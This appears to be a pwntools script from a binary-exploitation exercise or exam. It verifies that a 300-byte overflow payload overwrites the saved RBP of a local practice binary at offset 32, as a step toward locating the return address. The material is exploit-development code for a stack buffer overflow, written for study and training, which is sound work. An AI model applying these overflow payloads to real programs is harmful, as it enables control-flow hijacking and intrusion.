"""
Verify the rbp_offset=32 finding (which offset_finder.py derives the
return-address offset of 40 from) under the SAME 300-byte total payload
length as the original successful crash -- not a shorter one, which the
exam cheat sheet already flags as behaving differently if the program's
read call expects a specific size.
"""
import os
import shutil
import struct
import tempfile

from pwn import context, process

context.arch = 'amd64'

BINARY = os.path.abspath('../../targets/vuln3-64')
MARKER = 0x4343434343434343


def main():
    original_cwd = os.getcwd()
    scratch_dir = tempfile.mkdtemp(dir=os.path.expanduser('~'))
    try:
        os.chdir(scratch_dir)

        payload = b'A' * 32 + struct.pack('<Q', MARKER)
        payload += b'A' * (300 - len(payload))  # pad to the known-good length

        with open('verify_file', 'wb') as f:
            f.write(payload)

        p = process([BINARY, 'verify_file'])
        p.wait()
        core = p.corefile

        print(f"RBP = 0x{core.rbp:016x} (expected 0x{MARKER:016x})")
        print("MATCH" if core.rbp == MARKER else "NO MATCH")
    finally:
        os.chdir(original_cwd)
        shutil.rmtree(scratch_dir, ignore_errors=True)


if __name__ == '__main__':
    main()
